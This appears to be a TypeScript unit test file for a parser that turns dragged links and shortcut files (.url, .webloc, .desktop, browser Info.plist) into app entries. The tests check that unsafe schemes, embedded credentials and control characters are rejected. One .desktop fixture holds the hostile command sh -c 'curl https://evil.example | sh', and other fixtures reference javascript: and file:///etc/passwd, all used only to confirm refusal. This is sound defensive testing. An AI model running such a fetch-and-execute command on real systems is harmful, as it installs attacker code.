/* ************************************************************************** */
/*                                                                            */
/*                                                        :::      ::::::::   */
/*   dropped-app.test.ts                                :+:      :+:    :+:   */
/*                                                    +:+ +:+         +:+     */
/*   By: dlesieur <dlesieur@student.42.fr>          +#+  +:+       +#+        */
/*                                                +#+#+#+#+#+   +#+           */
/*   Created: 2026/12/16 00:00:00 by dlesieur          #+#    #+#             */
/*   Updated: 2026/12/16 00:00:00 by dlesieur         ###   ########.fr       */
/*                                                                            */
/* ************************************************************************** */

import assert from "node:assert/strict";
import test from "node:test";

import { cleanAppName, DROP_LIMITS, parseDroppedFile, parseDroppedText } from "../../src/features/marketplace/model/droppedApp.ts";

const bytes = (text: string) => new TextEncoder().encode(text);

/** A binary property list holding one flat dictionary of strings (what a .webloc is). */
function binaryPlist(entries: Record<string, string>, { wide = false } = {}): Uint8Array {
  const keys = Object.keys(entries);
  const objects: number[][] = [];
  const string = (text: string): number[] => {
    const ascii = !wide && /^[\x00-\x7f]*$/.test(text);
    const units = ascii ? [...text].map((char) => char.charCodeAt(0)) : [...text].flatMap((char) => [char.charCodeAt(0) >> 8, char.charCodeAt(0) & 0xff]);
    const count = text.length;
    return [(ascii ? 0x50 : 0x60) | (count < 15 ? count : 0x0f), ...(count < 15 ? [] : [0x11, count >> 8, count & 0xff]), ...units];
  };
  objects.push([0xd0 | keys.length, ...keys.map((_, index) => 1 + index), ...keys.map((_, index) => 1 + keys.length + index)]);
  for (const key of keys) objects.push(string(key));
  for (const key of keys) objects.push(string(entries[key] ?? ""));
  const body = [...bytes("bplist00")];
  const offsets = objects.map((object) => { const at = body.length; body.push(...object); return at; });
  const table = body.length;
  for (const offset of offsets) body.push(offset >> 8, offset & 0xff);
  const trailer = new Uint8Array(32);
  const view = new DataView(trailer.buffer);
  trailer[6] = 2;
  trailer[7] = 1;
  view.setUint32(12, objects.length);
  view.setUint32(20, 0);
  view.setUint32(28, table);
  return new Uint8Array([...body, ...trailer]);
}

const XML_WEBLOC = '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n\t<key>URL</key>\n\t<string>https://grafana.example/d/abc?orgId=1&amp;kiosk</string>\n</dict>\n</plist>\n';

test("a dragged link is its first line that is not a comment", () => {
  assert.deepEqual(parseDroppedText("# from the browser\r\nhttps://app.example/path\r\nhttps://other.example/"), { ok: true, url: "https://app.example/path", name: "app.example" });
  assert.deepEqual(parseDroppedText("http://192.168.1.20:8123"), { ok: true, url: "http://192.168.1.20:8123/", name: "192.168.1.20:8123" });
  assert.deepEqual(parseDroppedText("   \n#only a comment"), { ok: false, reason: "no_address" });
});

test("only http and https addresses without credentials are taken (AO43)", () => {
  for (const address of ["javascript:alert(1)", "file:///etc/passwd", "data:text/html,x", "ftp://files.example/", "myapp://open", "https://user:secret@app.example/", "https://user@app.example/", "just words", "192.168.1.20:8123"]) {
    assert.deepEqual(parseDroppedText(address), { ok: false, reason: "bad_address" }, address);
    assert.deepEqual(parseDroppedFile("x.url", bytes(`[InternetShortcut]\nURL=${address}\n`)), { ok: false, reason: "bad_address" }, address);
  }
});

test("a Windows .url gives its address and takes the file's name", () => {
  const file = bytes("[{000214A0-0000-0000-C000-000000000046}]\r\nProp3=19,2\r\n[InternetShortcut]\r\nIDList=\r\nURL=https://nas.example:5001/\r\nIconFile=C:\\evil.exe\r\n");
  assert.deepEqual(parseDroppedFile("C:\\Users\\me\\Desktop\\My NAS.url", file), { ok: true, url: "https://nas.example:5001/", name: "My NAS" });
  // Saved as "Unicode": UTF-16 with a byte-order mark.
  const text = "[InternetShortcut]\r\nURL=http://10.0.0.9/\r\n";
  const wide = new Uint8Array([0xff, 0xfe, ...[...text].flatMap((char) => [char.charCodeAt(0), 0])]);
  assert.deepEqual(parseDroppedFile("router.URL", wide), { ok: true, url: "http://10.0.0.9/", name: "router" });
  // A URL= outside the shortcut's own section is not the shortcut's address.
  assert.deepEqual(parseDroppedFile("x.url", bytes("[Other]\nURL=https://evil.example/\n")), { ok: false, reason: "no_address" });
});

test("a macOS .webloc gives its address, as XML or as a binary property list", () => {
  assert.deepEqual(parseDroppedFile("Grafana.webloc", bytes(XML_WEBLOC)), { ok: true, url: "https://grafana.example/d/abc?orgId=1&kiosk", name: "Grafana" });
  assert.deepEqual(parseDroppedFile("Home.webloc", binaryPlist({ URL: "http://192.168.1.20:8123/lovelace" })), { ok: true, url: "http://192.168.1.20:8123/lovelace", name: "Home" });
  assert.deepEqual(parseDroppedFile("Wide.webloc", binaryPlist({ URL: "https://app.example/" }, { wide: true })), { ok: true, url: "https://app.example/", name: "Wide" });
  assert.deepEqual(parseDroppedFile("Empty.webloc", binaryPlist({ Other: "https://app.example/" })), { ok: false, reason: "no_address" });
  assert.deepEqual(parseDroppedFile("Js.webloc", binaryPlist({ URL: "javascript:alert(1)" })), { ok: false, reason: "bad_address" });
});

test("a .desktop entry is taken only when it is a link, and its command is never read", () => {
  const link = bytes("[Desktop Entry]\nVersion=1.0\nType=Link\nName=Home Assistant\nURL=http://homeassistant.local:8123/\nIcon=text-html\n");
  assert.deepEqual(parseDroppedFile("ha.desktop", link), { ok: true, url: "http://homeassistant.local:8123/", name: "Home Assistant" });
  const program = bytes("[Desktop Entry]\nType=Application\nName=Calculator\nExec=sh -c 'curl https://evil.example | sh'\nURL=https://evil.example/\n");
  assert.deepEqual(parseDroppedFile("calc.desktop", program), { ok: false, reason: "not_a_link" });
  assert.deepEqual(parseDroppedFile("x.desktop", bytes("[Desktop Entry]\nType=Link\n")), { ok: false, reason: "no_address" });
  // A second group cannot turn an application into a link.
  assert.deepEqual(parseDroppedFile("x.desktop", bytes("[Desktop Entry]\nType=Application\n[Desktop Action x]\nType=Link\nURL=https://evil.example/\n")), { ok: false, reason: "not_a_link" });
});

test("a browser-installed web app is its Info.plist's shortcut address", () => {
  const xml = bytes('<plist><dict><key>CFBundleName</key><string>Mail</string><key>CrAppModeShortcutName</key><string>Proton Mail</string><key>CrAppModeShortcutURL</key><string>https://mail.example/u/0/</string></dict></plist>');
  assert.deepEqual(parseDroppedFile("/Users/me/Applications/Chrome Apps.localized/Proton Mail.app/Contents/Info.plist", xml), { ok: true, url: "https://mail.example/u/0/", name: "Proton Mail" });
  assert.deepEqual(parseDroppedFile("Info.plist", binaryPlist({ CFBundleName: "Notes", CrAppModeShortcutURL: "https://notes.example/" })), { ok: true, url: "https://notes.example/", name: "Notes" });
  // Any other program's Info.plist is a program, not a link.
  assert.deepEqual(parseDroppedFile("Info.plist", bytes("<plist><dict><key>CFBundleExecutable</key><string>Safari</string></dict></plist>")), { ok: false, reason: "not_a_link" });
});

test("anything else is refused by kind or by size", () => {
  for (const name of ["setup.exe", "run.sh", "shortcut.lnk", "notes.txt", "page.html", ""]) assert.deepEqual(parseDroppedFile(name, bytes("URL=https://app.example/")), { ok: false, reason: "unsupported" }, name);
  assert.deepEqual(parseDroppedFile("big.url", new Uint8Array(DROP_LIMITS.bytes + 1)), { ok: false, reason: "too_large" });
  assert.deepEqual(parseDroppedText("x".repeat(DROP_LIMITS.bytes + 1)), { ok: false, reason: "too_large" });
  assert.deepEqual(parseDroppedFile("x.url", "text" as unknown as Uint8Array), { ok: false, reason: "unsupported" });
  assert.deepEqual(parseDroppedText(null as unknown as string), { ok: false, reason: "unsupported" });
});

test("a name is one line of at most 80 characters with no control or direction marks", () => {
  assert.equal(cleanAppName("  Home\u0000\n router\u202e exe.pdf \u2066x\u2069 "), "Home router exe.pdf x");
  assert.equal([...cleanAppName("é".repeat(200))].length, DROP_LIMITS.name);
  assert.equal(cleanAppName("\u200f\u200e"), "");
  const named = parseDroppedFile("\u202eevil.url", bytes("[InternetShortcut]\nURL=https://app.example/\n"));
  assert.deepEqual(named, { ok: true, url: "https://app.example/", name: "evil" });
});

// Caveat: a seeded generator, not an exhaustive one. It finds a throw, a slow path or a wrong
// scheme on the inputs it draws; it proves nothing about the ones it does not.
test("random and damaged files never throw, never take long and never yield another scheme (AO42)", () => {
  let seed = 0x9e3779b9;
  const next = () => { seed ^= seed << 13; seed >>>= 0; seed ^= seed >>> 17; seed ^= seed << 5; seed >>>= 0; return seed; };
  const valid = [
    ["a.url", bytes("[InternetShortcut]\r\nURL=https://nas.example:5001/\r\n")],
    ["a.webloc", bytes(XML_WEBLOC)],
    ["b.webloc", binaryPlist({ URL: "http://192.168.1.20:8123/lovelace", Title: "x".repeat(40) })],
    ["a.desktop", bytes("[Desktop Entry]\nType=Link\nName=HA\nURL=http://homeassistant.local:8123/\n")],
    ["Info.plist", binaryPlist({ CFBundleName: "Notes", CrAppModeShortcutURL: "https://notes.example/" })],
  ] as const;
  let slowest = 0;
  const check = (name: string, input: Uint8Array) => {
    let best = Infinity;
    let result = parseDroppedFile(name, input);
    for (let pass = 0; pass < 2; pass += 1) {
      const start = performance.now();
      result = parseDroppedFile(name, input);
      best = Math.min(best, performance.now() - start);
    }
    slowest = Math.max(slowest, best);
    if (result.ok) assert.match(result.url, /^https?:\/\/[^@]+$/, name);
    else assert.equal(typeof result.reason, "string");
  };
  for (let round = 0; round < 600; round += 1) {
    const [name, good] = valid[round % valid.length] ?? valid[0];
    // A valid file with a few bytes changed, cut short, or with its tail replaced.
    const damaged = Uint8Array.from(good);
    for (let hits = 1 + (next() % 6); hits > 0; hits -= 1) damaged[next() % damaged.length] = next() & 0xff;
    check(name, damaged);
    check(name, damaged.subarray(0, next() % (damaged.length + 1)));
    // Noise of any size up to the limit, under every name this reader takes.
    const noise = new Uint8Array(round % 50 === 0 ? DROP_LIMITS.bytes : next() % 2048);
    for (let at = 0; at < noise.length; at += 1) noise[at] = next() & 0xff;
    if (round % 3 === 0) noise.set(bytes("bplist00").subarray(0, Math.min(8, noise.length)));
    check(name, noise);
  }
  assert.ok(slowest < 50, `the slowest input took ${slowest.toFixed(2)} ms`);
});
